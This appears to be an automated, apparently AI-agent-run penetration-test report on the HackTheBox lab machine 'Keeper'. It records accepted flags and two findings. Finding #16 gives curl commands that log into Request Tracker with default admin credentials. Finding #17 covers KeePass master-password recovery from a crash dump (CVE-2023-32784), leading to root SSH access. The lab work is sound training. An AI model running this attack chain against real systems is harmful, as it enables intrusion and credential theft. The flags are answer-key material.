# Keeper (HTB machine 556)

- **Difficulty** 29 (Easy), Linux
- **Started** 2026-11-26T06:57:46Z, IP `10.129.229.41`
- **ArTeX task** 9
- **User flag** `ab0569bb0c6aa84554749e28ff61efdc` — accepted
- **Root flag** `9124edd912212370a7cead5eb3833402` — accepted
- **Outcome** solved

## Captured

- Collector LLM run `20261126T024001Z-8b01caa6` — 145 blobs referencing `10.129.229.41`.
- ArTeX task `9`; local task DB status `done`; collector `dropped=0` recorded for the run.
- Findings:

  - **high** — Request Tracker 4.4.4 at http://tickets.keeper.htb/rt/ accepts the default administrator credentials root:<redacted>, giving full admin access to the ticketing … (finding #16, `default credentials / authentication weakness`)
  - **critical** — A world-readable KeePass crash dump in user lnorgaard's home leaks the master password (CVE-2023-32784), which opens passcodes.kdbx containing root's RSA … (finding #17, `credential exposure / privilege escalation (CVE-2023-32784)`)

## Evidence-backed expansion

### Enumeration

- Asset: 10.129.229.41:80 (nginx/1.18.0 (Ubuntu)), vhost tickets.keeper.htb. (finding #16)
- Endpoint: POST /rt/ login form, parameters user and pass (RT 4.4 login handler, cookie RT_SID_tickets.keeper.htb.80). (finding #16)
- Version: RT 4.4.4+dfsg-2ubuntu1 (Debian) (banner printed in every page footer); the 4.4 series is a legacy, end-of-life branch. (finding #16)
- Account affected: built-in root superuser (RT user id 14, "Enoch Root", root@localhost). (finding #16)
- Derived exposure: usernames (lnorgaard, id 27) and ticket content used as the foothold for host compromise. (finding #16)
- Host: keeper / 10.129.229.41 — Linux keeper 5.15.0-78-generic #85-Ubuntu SMP ... x86_64 (finding #17)
- Service: OpenSSH on tcp/22 (used for both lnorgaard and root) (finding #17)
- Web tier: Request Tracker 4.4.4 at http://tickets.keeper.htb/rt/ (initial access, see finding #16) (finding #17)
- Exposed artifact: /home/lnorgaard/RT30000.zip (-rw-r--r-- root:root, 87,391,651 B), containing KeePassDumpFull.dmp (253,395,188 B) and passcodes.kdbx (3,630 B) (finding #17)
- Vulnerable software: KeePass 2.x on Windows, vulnerable to CVE-2023-32784 (master-password disclosure from memory dumps; fixed in 2.54) (finding #17)

### Attack path

Listed by local ARTEX finding id; each recorded finding supplies its own enumeration scope, path, and reproduction detail.

**Finding #16 (high, `default credentials / authentication weakness`) — Request Tracker 4.4.4 at http://tickets.keeper.htb/rt/ accepts the default administrator credentials root:<redacted>, giving full admin access to the ticketing system and its …**
- **Attack path:** The Request Tracker (RT) 4.4.4 instance at http://tickets.keeper.htb/rt/ (10.129.229.41:80) accepts the vendor/stock administrator credentials root:<redacted> A single unauthenticated POST to the RT login endpoint yields a fully authenticated root administrator session, exposing all RT users, tickets, ticket history and the complete Admin menu.
- **Reproduction / commands:** (1) Resolve/force the vhost (no working DNS for HTB names) and confirm the unauthenticated state: curl -s --noproxy '*' --resolve tickets.keeper.htb:80:10.129.229.41 http://tickets.keeper.htb/rt/ → HTML title Login, RT.CurrentUser = {}. (2) Log in with the default credentials, persisting cookies: curl -s --noproxy '*' --resolve tickets.keeper.htb:80:10.129.229.41 -c cj.txt -b cj.txt -d 'user=<redacted>=<redacted>' http://tickets.keeper.htb/rt/ -o login1.html -w '%{http_code}\n' → 200. (3) Confirm the privileged session in the response body: title RT at a glance, strings Logged in as, two Logout occurrences, and "Name":"root" in the embedded RT.CurrentUser. (4) Reuse cj.txt against admin-only pages: curl -s --noproxy '*' --resolve tickets.keeper.htb:80:10.129.229.41 -b cj.txt http://tickets.keeper.htb/rt/Admin/Users/ → 200 28611 and a table containing 27 | lnorgaard | Lise Nørgaard | lnorgaard@keeper.htb and 14 | root | Enoch …

**Finding #17 (critical, `credential exposure / privilege escalation (CVE-2023-32784)`) — A world-readable KeePass crash dump in user lnorgaard's home leaks the master password (CVE-2023-32784), which opens passcodes.kdbx containing root's RSA private key, yielding a …**
- **Attack path:** On HTB host keeper (10.129.229.41), a KeePass crash dump left world-readable in /home/lnorgaard/ (RT30000.zip, mode -rw-r--r-- root root, 87,391,651 bytes) leaks the KeePass master password via CVE-2023-32784. That password opens passcodes.kdbx, which holds a 2048-bit RSA private key for root; using the key over SSH yields a full root shell. An unprivileged local user (lnorgaard, uid 1000) therefore escalates to root and can read /root/root.txt (<hex omitted>).
- **Reproduction / commands:** (1) Prerequisite (initial access, reported separately as finding #16): RT 4.4.4 accepts default admin credentials root:<redacted>; enumerating /rt/Admin/Users/ and ticket #300000 ("Issue with Keepass Client on Windows") exposes user lnorgaard and the fact that a KeePass … (2) Authenticate over SSH as the unprivileged user and inspect the home directory. The dump archive is world-readable and owned by root: ssh lnorgaard@10.129.229.41 # password: <redacted> ls -la ~ Observed: -rw-r--r-- 1 root root 87391651 ... RT30000.zip. (3) List the archive contents without extracting the 253 MB dump: unzip -l ~/RT30000.zip Shows KeePassDumpFull.dmp and passcodes.kdbx. (4) Recover the master password from the dump by locating UTF-16LE password buffers preceded by 0xCF 0x25 placeholder runs (CVE-2023-32784): unzip -p ~/RT30000.zip KeePassDumpFull.dmp | python3 fastdump.py /dev/stdin Output: per-position candidate sets, MAXIDX 16 …

### Privilege escalation

- **Finding #16 (high) — Request Tracker 4.4.4 at http://tickets.keeper.htb/rt/ accepts the default administrator credentials root:<redacted>, giving full admin access to the …:** The Request Tracker (RT) 4.4.4 instance at http://tickets.keeper.htb/rt/ (10.129.229.41:80) accepts the vendor/stock administrator credentials root:<redacted> A single unauthenticated POST to the RT login endpoint yields a fully authenticated root administrator session, exposing all RT users, tickets, ticket history and the complete Admin menu.
- **Finding #17 (critical) — A world-readable KeePass crash dump in user lnorgaard's home leaks the master password (CVE-2023-32784), which opens passcodes.kdbx containing root's …:** On HTB host keeper (10.129.229.41), a KeePass crash dump left world-readable in /home/lnorgaard/ (RT30000.zip, mode -rw-r--r-- root root, 87,391,651 bytes) leaks the KeePass master password via CVE-2023-32784. That password opens passcodes.kdbx, which holds a 2048-bit RSA private key for root; using the key over SSH yields a full root shell. An unprivileged local user (lnorgaard, uid 1000) therefore escalates to root and can read /root/root.txt (<hex omitted>).

### Outcome

- Queue state `solved`; retired `true` (`notes/queue.json`, id 556).
- Saved note metadata: user flag present (accepted); root flag present (accepted). Raw flag values remain in `flags.txt`.
- Local ARTEX task DB: `tasks.id=9` has status `done`, completed `2026-11-26T07:03:48.880685+00:00`.
- Findings recorded for this task: 2 (finding IDs #16, #17).
- Measured impact recorded in finding reports: #16: Credential spray size: 1 of 1 credential pairs tested (root:<redacted>) was accepted — 100% first-try success, zero lockout / zero rate limiting observed. Administrative data reached in the same session: 2 of 2 RT accounts enumerated (root id 14, lnorgaard id 27, both Enabled) … | #17: 1 of 1 root-owned artifact in the user's home was reachable by uid 1000: /home/lnorgaard/RT30000.zip with permissions -rw-r--r-- 1 root root 87391651 (observed through an SSH session running as uid 1000). 1 of 1 master password recovered from the dump (rødgrød med fløde) opened …

### Source references

- Queue entry: `notes/queue.json` (id 556, slug `keeper-556`, state `solved`, retired `true`).
- Task record: `data/tasks/9/` (20 files; task name `HTB Keeper (10.129.229.41)`).
- Local ARTEX task DB findings: #16, #17.
- Captured transcripts: `data/transcripts/conv-17.jsonl`, `data/transcripts/conv-18.jsonl`, `data/transcripts/exp9-planner.jsonl`, `data/transcripts/exp9-worker-i149.jsonl`, `data/transcripts/exp9-worker-i155.jsonl`.
- Collector LLM blobs: run `20261126T024001Z-8b01caa6` — 145 blobs referencing `10.129.229.41`.
- Historical ARTEX run log: `.work/logs/box-556.log` (main checkout).
